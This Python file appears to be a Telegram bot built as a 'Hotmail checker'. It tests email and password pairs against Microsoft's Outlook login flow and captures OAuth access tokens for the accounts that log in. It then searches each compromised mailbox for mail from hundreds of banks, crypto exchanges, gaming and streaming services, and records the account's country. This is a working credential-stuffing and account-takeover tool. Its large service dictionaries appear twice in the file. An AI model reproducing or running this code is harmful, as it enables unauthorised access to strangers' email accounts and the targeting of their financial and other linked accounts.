import telebot
import os
import sys
import time
import json
import uuid
import requests
import threading
import datetime
import re
import urllib.parse
import zipfile
from pathlib import Path
from concurrent.futures import ThreadPoolExecutor, as_completed

# Optional imports from original script
try:
    from colorama import Fore, Style, init
    init(autoreset=True)
    COLORS = True
except:
    COLORS = False
    class Fore:
        RED = GREEN = YELLOW = BLUE = MAGENTA = CYAN = WHITE = RESET = ""
    class Style:
        RESET_ALL = ""

try:
    import pycountry
    PYCOUNTRY = True
except:
    PYCOUNTRY = False

# Configuration from original script
MY_SIGNATURE = "@pyabrodies"
TELEGRAM_CHANNEL = "https://t.me/machitools"
WELCOME_VIDEO = "https://t.me/HoTmIlToOLs/38"

# Global
telegram_bot = None
user_id = None
lock = threading.Lock()

# Stats
stats = {
    'hits': 0,
    'bad': 0,
    'retry': 0,
    'checked': 0,
    'total': 0,
    'start_time': None,
    'platforms': {},
    'countries': {}
}

SERVICES_ALL = {
    "Facebook": "security@facebookmail.com", "Instagram": "security@mail.instagram.com", "TikTok": "register@account.tiktok.com", "Twitter/X": "info@x.com", "LinkedIn": "security-noreply@linkedin.com", "Snapchat": "no-reply@accounts.snapchat.com", "Discord": "noreply@discord.com", "Telegram": "security@telegram.org", "WhatsApp": "no-reply@whatsapp.com", "Pinterest": "noreply@pinterest.com", "Reddit": "noreply@reddit.com", "Tumblr": "noreply@tumblr.com", "WeChat": "noreply@wechat.com", "Line": "noreply@line.me", "Viber": "noreply@viber.com", "Kik": "no-reply@kik.com", "Skype": "no-reply@skype.com", "Zoom": "no-reply@zoom.us", "Microsoft Teams": "noreply@teams.microsoft.com", "Slack": "feedback@slack.com", "Mastodon": "notifications@mastodon.social", "Threads": "security@threads.net", "BeReal": "contact@bereal.com", "Clubhouse": "hello@clubhouse.com", "Twitch": "no-reply@twitch.tv", "YouTube": "no-reply@youtube.com", "Vimeo": "noreply@vimeo.com", "Dailymotion": "noreply@dailymotion.com", "Quora": "no-reply@quora.com", "Medium": "noreply@medium.com", "Substack": "noreply@substack.com", "Patreon": "membership@patreon.com", "Ko-fi": "hello@ko-fi.com", "OnlyFans": "support@onlyfans.com", "Fanhouse": "hello@fanhouse.app", "Meetup": "noreply@meetup.com", "Nextdoor": "noreply@nextdoor.com", "Yelp": "noreply@yelp.com", "Foursquare": "noreply@foursquare.com", "9GAG": "no-reply@9gag.com", "Steam": "noreply@steampowered.com", "Xbox": "xboxreps@engage.xbox.com", "PlayStation": "reply@txn-email.playstation.com", "Nintendo": "noreply@nintendo.net", "Epic Games": "help@acct.epicgames.com", "EA Sports": "EA@e.ea.com", "Ubisoft": "noreply@ubisoft.com", "Activision": "donotreply@activision.com", "Blizzard": "noreply@blizzard.com", "Riot Games": "no-reply@riotgames.com", "Roblox": "accounts@roblox.com", "Minecraft": "noreply@mojang.com", "Fortnite": "help@acct.epicgames.com", "Valorant": "no-reply@riotgames.com", "League of Legends": "no-reply@riotgames.com", "Apex Legends": "EA@e.ea.com", "Call of Duty": "noreply@activision.com", "PUBG": "noreply@pubgmobile.com", "Free Fire": "no-reply@garena.com", "Genshin Impact": "noreply@mihoyo.com", "Honkai Star Rail": "noreply@mihoyo.com", "Mobile Legends": "noreply@moonton.com", "Clash of Clans": "noreply@supercell.com", "Clash Royale": "noreply@supercell.com", "Brawl Stars": "noreply@supercell.com", "Among Us": "noreply@innersloth.com", "Fall Guys": "help@acct.epicgames.com", "Rocket League": "help@acct.epicgames.com", "FIFA": "EA@e.ea.com", "Madden NFL": "EA@e.ea.com", "NBA 2K": "support@2k.com", "GTA V": "noreply@rockstargames.com", "Red Dead": "noreply@rockstargames.com", "The Sims": "EA@e.ea.com", "Battlefield": "EA@e.ea.com", "Overwatch": "noreply@blizzard.com", "World of Warcraft": "noreply@blizzard.com", "Hearthstone": "noreply@blizzard.com", "Diablo": "noreply@blizzard.com", "Destiny": "noreply@bungie.net", "Halo": "xboxreps@engage.xbox.com", "Counter-Strike": "noreply@steampowered.com", "Dota 2": "noreply@steampowered.com", "Rainbow Six": "noreply@ubisoft.com", "Assassin\'s Creed": "noreply@ubisoft.com", "Far Cry": "noreply@ubisoft.com", "Watch Dogs": "noreply@ubisoft.com", "Warframe": "noreply@warframe.com", "Paladins": "noreply@hirezstudios.com", "Smite": "noreply@hirezstudios.com", "Rogue Company": "noreply@hirezstudios.com", "War Thunder": "support@gaijin.net", "World of Tanks": "noreply@wargaming.net", "Crossfire": "noreply@z8games.com", "Garena": "no-reply@garena.com", "Cookie Run": "help@devsisters.com", "Candy Crush": "noreply@king.com", "Pokémon GO": "noreply@nianticlabs.com", "RAID Shadow": "noreply@plarium.com", "AFK Arena": "noreply@lilithgames.com", "Netflix": "info@account.netflix.com", "Spotify": "no-reply@spotify.com", "Disney+": "no-reply@disneyplus.com", "HBO Max": "do_not_reply@hbomax.com", "Amazon Prime": "no-reply@amazon.com", "YouTube Premium": "no-reply@youtube.com", "Apple TV+": "no_reply@email.apple.com", "Apple Music": "no_reply@email.apple.com", "Hulu": "account@hulu.com", "Paramount+": "noreply@paramountplus.com", "Peacock": "noreply@peacocktv.com", "Discovery+": "noreply@discoveryplus.com", "Crunchyroll": "noreply@crunchyroll.com", "Funimation": "noreply@funimation.com", "VRV": "noreply@vrv.co", "Tidal": "noreply@tidal.com", "Deezer": "no-reply@deezer.com", "SoundCloud": "noreply@soundcloud.com", "Pandora": "do-not-reply@pandora.com", "iHeartRadio": "noreply@iheart.com", "Audible": "do-not-reply@audible.com", "Scribd": "noreply@scribd.com", "Kindle Unlimited": "no-reply@amazon.com", "ESPN+": "noreply@espn.com", "DAZN": "noreply@dazn.com", "Showtime": "noreply@showtime.com", "Starz": "noreply@starz.com", "Cinemax": "noreply@cinemax.com", "Pluto TV": "noreply@pluto.tv", "Tubi": "noreply@tubi.tv", "Vudu": "noreply@vudu.com", "Plex": "noreply@plex.tv", "Emby": "noreply@emby.media", "Jellyfin": "noreply@jellyfin.org", "Kodi": "noreply@kodi.tv", "Amazon": "no-reply@amazon.com", "eBay": "ebay@ebay.com", "AliExpress": "no-reply@aliexpress.com", "Walmart": "noreply@walmart.com", "Target": "noreply@target.com", "Best Buy": "BestBuyInfo@emailinfo.bestbuy.com", "Newegg": "info@email.newegg.com", "Etsy": "noreply@etsy.com", "Wish": "noreply@wish.com", "Shein": "noreply@shein.com", "Temu": "noreply@temu.com", "Shopee": "noreply@shopee.com", "Lazada": "noreply@lazada.com", "Zalando": "noreply@zalando.com", "ASOS": "noreply@asos.com", "Nike": "nikeemail@nike.com", "Adidas": "noreply@adidas.com", "Zara": "noreply@zara.com", "H&M": "noreply@hm.com", "Uniqlo": "info@uniqlo.com", "Forever 21": "noreply@forever21.com", "Gap": "email@gap.com", "Old Navy": "email@oldnavy.com", "Macy\'s": "noreply@macys.com", "Nordstrom": "noreply@nordstrom.com", "Sephora": "noreply@sephora.com", "Ulta": "guestservices@ulta.com", "Home Depot": "noreply@homedepot.com", "Lowe\'s": "noreply@lowes.com", "IKEA": "noreply@ikea.com", "Wayfair": "noreply@wayfair.com", "Overstock": "noreply@overstock.com", "Zappos": "noreply@zappos.com", "Foot Locker": "noreply@footlocker.com", "StockX": "noreply@stockx.com", "GOAT": "noreply@goat.com", "Farfetch": "noreply@farfetch.com", "Depop": "noreply@depop.com", "Poshmark": "noreply@poshmark.com", "Mercari": "noreply@mercari.com", "PayPal": "service@paypal.com", "Venmo": "venmo@venmo.com", "Cash App": "cash@square.com", "Zelle": "noreply@zellepay.com", "Stripe": "no-reply@stripe.com", "Square": "noreply@square.com", "Binance": "do-not-reply@ses.binance.com", "Coinbase": "no-reply@coinbase.com", "Kraken": "noreply@kraken.com", "Crypto.com": "no-reply@crypto.com", "KuCoin": "noreply@kucoin.com", "Bitfinex": "noreply@bitfinex.com", "Gemini": "noreply@gemini.com", "Bitstamp": "noreply@bitstamp.net", "OKX": "noreply@okx.com", "Bybit": "noreply@bybit.com", "Huobi": "noreply@huobi.com", "Revolut": "noreply@revolut.com", "Wise": "noreply@wise.com", "Skrill": "do-not-reply@skrill.com", "Neteller": "noreply@neteller.com", "Payoneer": "noreply@payoneer.com", "WebMoney": "noreply@webmoney.ru", "Perfect Money": "noreply@perfectmoney.is", "Robinhood": "noreply@robinhood.com", "eToro": "noreply@etoro.com", "TD Ameritrade": "noreply@tdameritrade.com", "Fidelity": "noreply@fidelity.com", "Charles Schwab": "noreply@schwab.com", "Interactive Brokers": "noreply@ibkr.com", "ChatGPT": "noreply@openai.com", "OpenAI": "noreply@openai.com", "Claude AI": "noreply@anthropic.com", "Anthropic": "noreply@anthropic.com", "Google Gemini": "noreply@google.com", "Google Bard": "noreply@google.com", "Microsoft Copilot": "noreply@microsoft.com", "Bing AI": "noreply@microsoft.com", "Grok": "noreply@x.ai", "Perplexity AI": "noreply@perplexity.ai", "DeepSeek": "noreply@deepseek.com", "Poe": "noreply@poe.com", "Character.AI": "noreply@character.ai", "Replika": "noreply@replika.ai", "Jasper": "noreply@jasper.ai", "Copy.ai": "noreply@copy.ai", "Writesonic": "noreply@writesonic.com", "Notion AI": "team@makenotion.com", "Grammarly": "noreply@grammarly.com", "QuillBot": "noreply@quillbot.com", "Midjourney": "noreply@midjourney.com", "DALL-E": "noreply@openai.com", "Stable Diffusion": "noreply@stability.ai", "Runway": "noreply@runwayml.com", "ElevenLabs": "noreply@elevenlabs.io", "Udemy": "no-reply@udemy.com", "Coursera": "no-reply@coursera.org", "edX": "no-reply@edx.org", "Khan Academy": "noreply@khanacademy.org", "Skillshare": "hello@skillshare.com", "LinkedIn Learning": "noreply@linkedin.com", "Pluralsight": "noreply@pluralsight.com", "DataCamp": "noreply@datacamp.com", "Codecademy": "noreply@codecademy.com", "Duolingo": "hello@duolingo.com", "Babbel": "noreply@babbel.com", "Rosetta Stone": "noreply@rosettastone.com", "Memrise": "hello@memrise.com", "Brilliant": "noreply@brilliant.org", "MasterClass": "noreply@masterclass.com", "Domestika": "noreply@domestika.org", "CreativeLive": "noreply@creativelive.com", "Udacity": "noreply@udacity.com", "FutureLearn": "noreply@futurelearn.com", "Great Courses Plus": "noreply@thegreatcoursesplus.com"
}

SERVICES_SOCIAL = {k: v for k, v in SERVICES_ALL.items() if k in [
    "Facebook", "Instagram", "TikTok", "Twitter/X", "LinkedIn", "Snapchat",
    "Discord", "Telegram", "WhatsApp", "Pinterest", "Reddit", "Tumblr",
    "WeChat", "Line", "Viber", "Kik", "Skype", "Zoom", "Microsoft Teams",
    "Slack", "Mastodon", "Threads", "BeReal", "Clubhouse", "Twitch",
    "YouTube", "Vimeo", "Dailymotion", "Quora", "Medium", "Substack",
    "Patreon", "Ko-fi", "OnlyFans", "Fanhouse", "Meetup", "Nextdoor",
    "Yelp", "Foursquare", "9GAG"
]}

SERVICES_GAMING = {k: v for k, v in SERVICES_ALL.items() if k in [
    "Steam", "Xbox", "PlayStation", "Nintendo", "Epic Games", "EA Sports",
    "Ubisoft", "Activision", "Blizzard", "Riot Games", "Roblox", "Minecraft",
    "Fortnite", "Valorant", "League of Legends", "Apex Legends", "Call of Duty",
    "PUBG", "Free Fire", "Genshin Impact", "Honkai Star Rail", "Mobile Legends",
    "Clash of Clans", "Clash Royale", "Brawl Stars", "Among Us", "Fall Guys",
    "Rocket League", "FIFA", "Madden NFL", "NBA 2K", "GTA V", "Red Dead",
    "The Sims", "Battlefield", "Overwatch", "World of Warcraft", "Hearthstone",
    "Diablo", "Destiny", "Halo", "Counter-Strike", "Dota 2", "Rainbow Six",
    "Assassin\'s Creed", "Far Cry", "Watch Dogs", "Warframe", "Paladins",
    "Smite", "Rogue Company", "War Thunder", "World of Tanks", "Crossfire",
    "Garena", "Cookie Run", "Candy Crush", "Pokémon GO", "RAID Shadow", "AFK Arena"
]}

SERVICES_STREAMING = {k: v for k, v in SERVICES_ALL.items() if k in [
    "Netflix", "Spotify", "Disney+", "HBO Max", "Amazon Prime", "YouTube Premium",
    "Apple TV+", "Apple Music", "Hulu", "Paramount+", "Peacock", "Discovery+",
    "Crunchyroll", "Funimation", "VRV", "Tidal", "Deezer", "SoundCloud",
    "Pandora", "iHeartRadio", "Audible", "Scribd", "Kindle Unlimited",
    "ESPN+", "DAZN", "Showtime", "Starz", "Cinemax", "Pluto TV", "Tubi",
    "Vudu", "Plex", "Emby", "Jellyfin", "Kodi"
]}

SERVICES_SHOPPING = {k: v for k, v in SERVICES_ALL.items() if k in [
    "Amazon", "eBay", "AliExpress", "Walmart", "Target", "Best Buy", "Newegg",
    "Etsy", "Wish", "Shein", "Temu", "Shopee", "Lazada", "Zalando", "ASOS",
    "Nike", "Adidas", "Zara", "H&M", "Uniqlo", "Forever 21", "Gap", "Old Navy",
    "Macy\'s", "Nordstrom", "Sephora", "Ulta", "Home Depot", "Lowe\'s", "IKEA",
    "Wayfair", "Overstock", "Zappos", "Foot Locker", "StockX", "GOAT",
    "Farfetch", "Depop", "Poshmark", "Mercari"
]}

SERVICES_FINANCE = {k: v for k, v in SERVICES_ALL.items() if k in [
    "PayPal", "Venmo", "Cash App", "Zelle", "Stripe", "Square", "Binance",
    "Coinbase", "Kraken", "Crypto.com", "KuCoin", "Bitfinex", "Gemini",
    "Bitstamp", "OKX", "Bybit", "Huobi", "Revolut", "Wise", "Skrill",
    "Neteller", "Payoneer", "WebMoney", "Perfect Money", "Robinhood",
    "eToro", "TD Ameritrade", "Fidelity", "Charles Schwab", "Interactive Brokers"
]}

SERVICES_AI = {k: v for k, v in SERVICES_ALL.items() if k in [
    "ChatGPT", "OpenAI", "Claude AI", "Anthropic", "Google Gemini", "Google Bard",
    "Microsoft Copilot", "Bing AI", "Grok", "Perplexity AI", "DeepSeek", "Poe",
    "Character.AI", "Replika", "Jasper", "Copy.ai", "Writesonic", "Notion AI",
    "Grammarly", "QuillBot", "Midjourney", "DALL-E", "Stable Diffusion",
    "Runway", "ElevenLabs"
]}

SERVICES_EDUCATION = {k: v for k, v in SERVICES_ALL.items() if k in [
    "Udemy", "Coursera", "edX", "Khan Academy", "Skillshare", "LinkedIn Learning",
    "Pluralsight", "DataCamp", "Codecademy", "Duolingo", "Babbel", "Rosetta Stone",
    "Memrise", "Brilliant", "MasterClass", "Domestika", "CreativeLive",
    "Udacity", "FutureLearn", "Great Courses Plus"
]}

# --- Telegram Bot Setup ---
# Replace 'YOUR_BOT_TOKEN' with your actual Telegram Bot API Token
BOT_TOKEN = os.environ.get('TELEGRAM_BOT_TOKEN', 'YOUR_BOT_TOKEN')
if BOT_TOKEN == 'YOUR_BOT_TOKEN':
    print("Hata: TELEGRAM_BOT_TOKEN ortam değişkeni ayarlanmadı veya varsayılan değer kullanılıyor.")
    print("Lütfen botunuzun API token'ını TELEGRAM_BOT_TOKEN ortam değişkeni olarak ayarlayın.")
    sys.exit(1)

bot = telebot.TeleBot(BOT_TOKEN)

# --- Hotmail Checker Class (adapted from original script) ---
class Checker:
    @staticmethod
    def check_account(email, password):
        """Check account - REAL from bot.py"""
        try:
            session = requests.Session()
            
            url1 = f"https://odc.officeapps.live.com/odc/emailhrd/getidp?hm=1&emailAddress={email}"
            headers1 = {
                "X-OneAuth-AppName": "Outlook Lite",
                "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 9; SM-G975N)",
            }
            
            r1 = session.get(url1, headers=headers1, timeout=10)
            
            if "MSAccount" not in r1.text:
                return {"status": "BAD"}
            
            params = {
                "client_info": "1",
                "haschrome": "1",
                "login_hint": email,
                "mkt": "en",
                "response_type": "code",
                "client_id": "e9b154d0-7658-433b-bb25-6b8e0a8a7c59",
                "scope": "profile openid offline_access https://outlook.office.com/M365.Access",
                "redirect_uri": "msauth://com.microsoft.outlooklite/fcg80qvoM1YMKJZibjBwQcDfOno%3D"
            }
            
            url_auth = f"https://login.microsoftonline.com/consumers/oauth2/v2.0/authorize?{urllib.parse.urlencode(params)}"
            r2 = session.get(url_auth, timeout=10)
            
            url_match = re.search(r'urlPost":"([^"]+)"', r2.text)
            ppft_match = re.search(r'name=\\"PPFT\\" id=\\"i0327\\" value=\\"([^"]+)"', r2.text)
            
            if not url_match or not ppft_match:
                return {"status": "BAD"}
            
            post_url = url_match.group(1).replace("\\/", "/")
            ppft = ppft_match.group(1)
            
            login_data = f"i13=1&login={email}&loginfmt={email}&type=11&LoginOptions=1&passwd={password}&ps=2&PPFT={ppft}&PPSX=PassportR&i19=9960"
            
            r3 = session.post(post_url, data=login_data, headers={
                "Content-Type": "application/x-www-form-urlencoded",
                "User-Agent": "Mozilla/5.0"
            }, allow_redirects=False, timeout=10)
            
            if "password is incorrect" in r3.text.lower() or "error" in r3.text.lower():
                return {"status": "BAD"}
            
            location = r3.headers.get("Location", "")
            if not location or "code=" not in location:
                return {"status": "BAD"}
            
            code_match = re.search(r'code=([^&]+)', location)
            if not code_match:
                return {"status": "BAD"}
            
            code = code_match.group(1)
            
            token_data = {
                "client_info": "1",
                "client_id": "e9b154d0-7658-433b-bb25-6b8e0a8a7c59",
                "redirect_uri": "msauth://com.microsoft.outlooklite/fcg80qvoM1YMKJZibjBwQcDfOno%3D",
                "grant_type": "authorization_code",
                "code": code,
                "scope": "profile openid offline_access https://outlook.office.com/M365.Access"
            }
            
            r4 = session.post("https://login.microsoftonline.com/consumers/oauth2/v2.0/token", 
                            data=token_data, timeout=10)
            
            if "access_token" not in r4.text:
                return {"status": "BAD"}
            
            token_json = r4.json()
            access_token = token_json["access_token"]
            
            mspcid = None
            for cookie in session.cookies:
                if cookie.name == "MSPCID":
                    mspcid = cookie.value.upper()
                    break
            
            if not mspcid:
                mspcid = str(uuid.uuid4()).upper()
            
            return {
                "status": "HIT",
                "token": access_token,
                "cid": mspcid
            }
            
        except Exception as e:
            print(f"Hata check_account: {e}")
            return {"status": "RETRY"}

    @staticmethod
    def check_services(email, password, token, cid, services_dict):
        """Check services"""
        found_services = []
        
        try:
            search_url = "https://outlook.live.com/search/api/v2/query"
            
            headers = {
                "User-Agent": "Outlook-Android/2.0",
                "Accept": "application/json",
                "Authorization": f"Bearer {token}",
                "X-AnchorMailbox": f"CID:{cid}",
                "Host": "substrate.office.com"
            }
            
            for service_name, sender_email in services_dict.items():
                try:
                    payload = {
                        "Cvid": str(uuid.uuid4()),
                        "Scenario": {"Name": "owa.react"},
                        "TimeZone": "UTC",
                        "TextDecorations": "Off",
                        "EntityRequests": [{
                            "EntityType": "Conversation",
                            "ContentSources": ["Exchange"],
                            "Filter": {"Or": [{"Term": {"DistinguishedFolderName": "msgfolderroot"}}]},
                            "From": 0,
                            "Query": {"QueryString": f"from:{sender_email}"},
                            "Size": 1,
                            "Sort": [{"Field": "Time", "SortDirection": "Desc"}]
                        }]
                    }
                    
                    r = requests.post(search_url, json=payload, headers=headers, timeout=8)
                    
                    if r.status_code == 200:
                        data = r.json()
                        if 'EntitySets' in data:
                            for entity_set in data['EntitySets']:
                                if 'ResultSets' in entity_set:
                                    for result_set in entity_set['ResultSets']:
                                        total = result_set.get('Total', 0)
                                        if total > 0:
                                            found_services.append(service_name)
                                            break
                    
                    time.sleep(0.1)
                except Exception as e:
                    print(f"Hata check_services (iç döngü): {e}")
                    continue
            
            return found_services
        except Exception as e:
            print(f"Hata check_services (dış döngü): {e}")
            return found_services

    @staticmethod
    def get_country(token, cid):
        """Get country"""
        try:
            headers = {
                "User-Agent": "Outlook-Android/2.0",
                "Accept": "application/json",
                "Authorization": f"Bearer {token}",
                "X-AnchorMailbox": f"CID:{cid}",
                "Host": "substrate.office.com"
            }
            
            response = requests.get(
                "https://substrate.office.com/profileb2/v2.0/me/V1Profile",
                headers=headers,
                timeout=20
            ).json()
            
            country = response.get('accounts', [{}])[0].get('location', 'Unknown')
            if PYCOUNTRY and country != 'Unknown':
                try:
                    country_name = pycountry.countries.get(alpha_2=country).name
                    return country_name
                except:
                    pass
            return country
        except Exception as e:
            print(f"Hata get_country: {e}")
            return "Unknown"

# --- Service Dictionaries (copied from original script) ---
SERVICES_ALL = {
    "Facebook": "security@facebookmail.com", "Instagram": "security@mail.instagram.com", "TikTok": "register@account.tiktok.com", "Twitter/X": "info@x.com", "LinkedIn": "security-noreply@linkedin.com", "Snapchat": "no-reply@accounts.snapchat.com", "Discord": "noreply@discord.com", "Telegram": "security@telegram.org", "WhatsApp": "no-reply@whatsapp.com", "Pinterest": "no-reply@pinterest.com", "Reddit": "noreply@reddit.com", "Tumblr": "no-reply@tumblr.com", "WeChat": "noreply@wechat.com", "Line": "noreply@line.me", "Viber": "noreply@viber.com", "Kik": "no-reply@kik.com", "Skype": "no-reply@skype.com", "Zoom": "no-reply@zoom.us", "Microsoft Teams": "noreply@teams.microsoft.com", "Slack": "feedback@slack.com", "Mastodon": "notifications@mastodon.social", "Threads": "security@threads.net", "BeReal": "contact@bereal.com", "Clubhouse": "hello@clubhouse.com", "Twitch": "no-reply@twitch.tv", "YouTube": "no-reply@youtube.com", "Vimeo": "noreply@vimeo.com", "Dailymotion": "noreply@dailymotion.com", "Quora": "no-reply@quora.com", "Medium": "noreply@medium.com", "Substack": "noreply@substack.com", "Patreon": "membership@patreon.com", "Ko-fi": "hello@ko-fi.com", "OnlyFans": "support@onlyfans.com", "Fanhouse": "hello@fanhouse.app", "Meetup": "noreply@meetup.com", "Nextdoor": "noreply@nextdoor.com", "Yelp": "noreply@yelp.com", "Foursquare": "noreply@foursquare.com", "9GAG": "no-reply@9gag.com", "Steam": "noreply@steampowered.com", "Xbox": "xboxreps@engage.xbox.com", "PlayStation": "reply@txn-email.playstation.com", "Nintendo": "noreply@nintendo.net", "Epic Games": "help@acct.epicgames.com", "EA Sports": "EA@e.ea.com", "Ubisoft": "noreply@ubisoft.com", "Activision": "donotreply@activision.com", "Blizzard": "noreply@blizzard.com", "Riot Games": "no-reply@riotgames.com", "Roblox": "accounts@roblox.com", "Minecraft": "noreply@mojang.com", "Fortnite": "help@acct.epicgames.com", "Valorant": "no-reply@riotgames.com", "League of Legends": "no-reply@riotgames.com", "Apex Legends": "EA@e.ea.com", "Call of Duty": "noreply@activision.com", "PUBG": "noreply@pubgmobile.com", "Free Fire": "no-reply@garena.com", "Genshin Impact": "noreply@mihoyo.com", "Honkai Star Rail": "noreply@mihoyo.com", "Mobile Legends": "noreply@moonton.com", "Clash of Clans": "noreply@supercell.com", "Clash Royale": "noreply@supercell.com", "Brawl Stars": "noreply@supercell.com", "Among Us": "noreply@innersloth.com", "Fall Guys": "help@acct.epicgames.com", "Rocket League": "help@acct.epicgames.com", "FIFA": "EA@e.ea.com", "Madden NFL": "EA@e.ea.com", "NBA 2K": "support@2k.com", "GTA V": "noreply@rockstargames.com", "Red Dead": "noreply@rockstargames.com", "The Sims": "EA@e.ea.com", "Battlefield": "EA@e.ea.com", "Overwatch": "noreply@blizzard.com", "World of Warcraft": "noreply@blizzard.com", "Hearthstone": "noreply@blizzard.com", "Diablo": "noreply@blizzard.com", "Destiny": "noreply@bungie.net", "Halo": "xboxreps@engage.xbox.com", "Counter-Strike": "noreply@steampowered.com", "Dota 2": "noreply@steampowered.com", "Rainbow Six": "noreply@ubisoft.com", "Assassin's Creed": "noreply@ubisoft.com", "Far Cry": "noreply@ubisoft.com", "Watch Dogs": "noreply@ubisoft.com", "Warframe": "noreply@warframe.com", "Paladins": "noreply@hirezstudios.com", "Smite": "noreply@hirezstudios.com", "Rogue Company": "noreply@hirezstudios.com", "War Thunder": "support@gaijin.net", "World of Tanks": "noreply@wargaming.net", "Crossfire": "noreply@z8games.com", "Garena": "no-reply@garena.com", "Cookie Run": "help@devsisters.com", "Candy Crush": "noreply@king.com", "Pokémon GO": "noreply@nianticlabs.com", "RAID Shadow": "noreply@plarium.com", "AFK Arena": "noreply@lilithgames.com", "Netflix": "info@account.netflix.com", "Spotify": "no-reply@spotify.com", "Disney+": "no-reply@disneyplus.com", "HBO Max": "do_not_reply@hbomax.com", "Amazon Prime": "no-reply@amazon.com", "YouTube Premium": "no-reply@youtube.com", "Apple TV+": "no_reply@email.apple.com", "Apple Music": "no_reply@email.apple.com", "Hulu": "account@hulu.com", "Paramount+": "noreply@paramountplus.com", "Peacock": "noreply@peacocktv.com", "Discovery+": "noreply@discoveryplus.com", "Crunchyroll": "noreply@crunchyroll.com", "Funimation": "noreply@funimation.com", "VRV": "noreply@vrv.co", "Tidal": "noreply@tidal.com", "Deezer": "no-reply@deezer.com", "SoundCloud": "noreply@soundcloud.com", "Pandora": "do-not-reply@pandora.com", "iHeartRadio": "noreply@iheart.com", "Audible": "do-not-reply@audible.com", "Scribd": "noreply@scribd.com", "Kindle Unlimited": "no-reply@amazon.com", "ESPN+": "noreply@espn.com", "DAZN": "noreply@dazn.com", "Showtime": "noreply@showtime.com", "Starz": "noreply@starz.com", "Cinemax": "noreply@cinemax.com", "Pluto TV": "noreply@pluto.tv", "Tubi": "noreply@tubi.tv", "Vudu": "noreply@vudu.com", "Plex": "noreply@plex.tv", "Emby": "noreply@emby.media", "Jellyfin": "noreply@jellyfin.org", "Kodi": "noreply@kodi.tv", "Amazon": "no-reply@amazon.com", "eBay": "ebay@ebay.com", "AliExpress": "no-reply@aliexpress.com", "Walmart": "noreply@walmart.com", "Target": "noreply@target.com", "Best Buy": "BestBuyInfo@emailinfo.bestbuy.com", "Newegg": "info@email.newegg.com", "Etsy": "noreply@etsy.com", "Wish": "noreply@wish.com", "Shein": "noreply@shein.com", "Temu": "noreply@temu.com", "Shopee": "noreply@shopee.com", "Lazada": "noreply@lazada.com", "Zalando": "noreply@zalando.com", "ASOS": "noreply@asos.com", "Nike": "nikeemail@nike.com", "Adidas": "noreply@adidas.com", "Zara": "noreply@zara.com", "H&M": "noreply@hm.com", "Uniqlo": "info@uniqlo.com", "Forever 21": "noreply@forever21.com", "Gap": "email@gap.com", "Old Navy": "email@oldnavy.com", "Macy's": "noreply@macys.com", "Nordstrom": "noreply@nordstrom.com", "Sephora": "noreply@sephora.com", "Ulta": "guestservices@ulta.com", "Home Depot": "noreply@homedepot.com", "Lowe's": "noreply@lowes.com", "IKEA": "noreply@ikea.com", "Wayfair": "noreply@wayfair.com", "Overstock": "noreply@overstock.com", "Zappos": "noreply@zappos.com", "Foot Locker": "noreply@footlocker.com", "StockX": "noreply@stockx.com", "GOAT": "noreply@goat.com", "Farfetch": "noreply@farfetch.com", "Depop": "noreply@depop.com", "Poshmark": "noreply@poshmark.com", "Mercari": "noreply@mercari.com", "PayPal": "service@paypal.com", "Venmo": "venmo@venmo.com", "Cash App": "cash@square.com", "Zelle": "noreply@zellepay.com", "Stripe": "no-reply@stripe.com", "Square": "noreply@square.com", "Binance": "do-not-reply@ses.binance.com", "Coinbase": "no-reply@coinbase.com", "Kraken": "noreply@kraken.com", "Crypto.com": "no-reply@crypto.com", "KuCoin": "noreply@kucoin.com", "Bitfinex": "noreply@bitfinex.com", "Gemini": "noreply@gemini.com", "Bitstamp": "noreply@bitstamp.net", "OKX": "noreply@okx.com", "Bybit": "noreply@bybit.com", "Huobi": "noreply@huobi.com", "Revolut": "noreply@revolut.com", "Wise": "noreply@wise.com", "Skrill": "do-not-reply@skrill.com", "Neteller": "noreply@neteller.com", "Payoneer": "noreply@payoneer.com", "WebMoney": "noreply@webmoney.ru", "Perfect Money": "noreply@perfectmoney.is", "Robinhood": "noreply@robinhood.com", "eToro": "noreply@etoro.com", "TD Ameritrade": "noreply@tdameritrade.com", "Fidelity": "noreply@fidelity.com", "Charles Schwab": "noreply@schwab.com", "Interactive Brokers": "noreply@ibkr.com", "ChatGPT": "noreply@openai.com", "OpenAI": "noreply@openai.com", "Claude AI": "noreply@anthropic.com", "Anthropic": "noreply@anthropic.com", "Google Gemini": "noreply@google.com", "Google Bard": "noreply@google.com", "Microsoft Copilot": "noreply@microsoft.com", "Bing AI": "noreply@microsoft.com", "Grok": "noreply@x.ai", "Perplexity AI": "noreply@perplexity.ai", "DeepSeek": "noreply@deepseek.com", "Poe": "noreply@poe.com", "Character.AI": "noreply@character.ai", "Replika": "noreply@replika.ai", "Jasper": "noreply@jasper.ai", "Copy.ai": "noreply@copy.ai", "Writesonic": "noreply@writesonic.com", "Notion AI": "team@makenotion.com", "Grammarly": "noreply@grammarly.com", "QuillBot": "noreply@quillbot.com", "Midjourney": "noreply@midjourney.com", "DALL-E": "noreply@openai.com", "Stable Diffusion": "noreply@stability.ai", "Runway": "noreply@runwayml.com", "ElevenLabs": "noreply@elevenlabs.io", "Udemy": "no-reply@udemy.com", "Coursera": "no-reply@coursera.org", "edX": "no-reply@edx.org", "Khan Academy": "noreply@khanacademy.org", "Skillshare": "hello@skillshare.com", "LinkedIn Learning": "noreply@linkedin.com", "Pluralsight": "noreply@pluralsight.com", "DataCamp": "noreply@datacamp.com", "Codecademy": "noreply@codecademy.com", "Duolingo": "hello@duolingo.com", "Babbel": "noreply@babbel.com", "Rosetta Stone": "noreply@rosettastone.com", "Memrise": "hello@memrise.com", "Brilliant": "noreply@brilliant.org", "MasterClass": "noreply@masterclass.com", "Domestika": "noreply@domestika.org", "CreativeLive": "noreply@creativelive.com", "Udacity": "noreply@udacity.com", "FutureLearn": "noreply@futurelearn.com", "Great Courses Plus": "noreply@thegreatcoursesplus.com"
}

SERVICES_SOCIAL = {k: v for k, v in SERVICES_ALL.items() if k in [
    "Facebook", "Instagram", "TikTok", "Twitter/X", "LinkedIn", "Snapchat",
    "Discord", "Telegram", "WhatsApp", "Pinterest", "Reddit", "Tumblr",
    "WeChat", "Line", "Viber", "Kik", "Skype", "Zoom", "Microsoft Teams",
    "Slack", "Mastodon", "Threads", "BeReal", "Clubhouse", "Twitch",
    "YouTube", "Vimeo", "Dailymotion", "Quora", "Medium", "Substack",
    "Patreon", "Ko-fi", "OnlyFans", "Fanhouse", "Meetup", "Nextdoor",
    "Yelp", "Foursquare", "9GAG"
]}

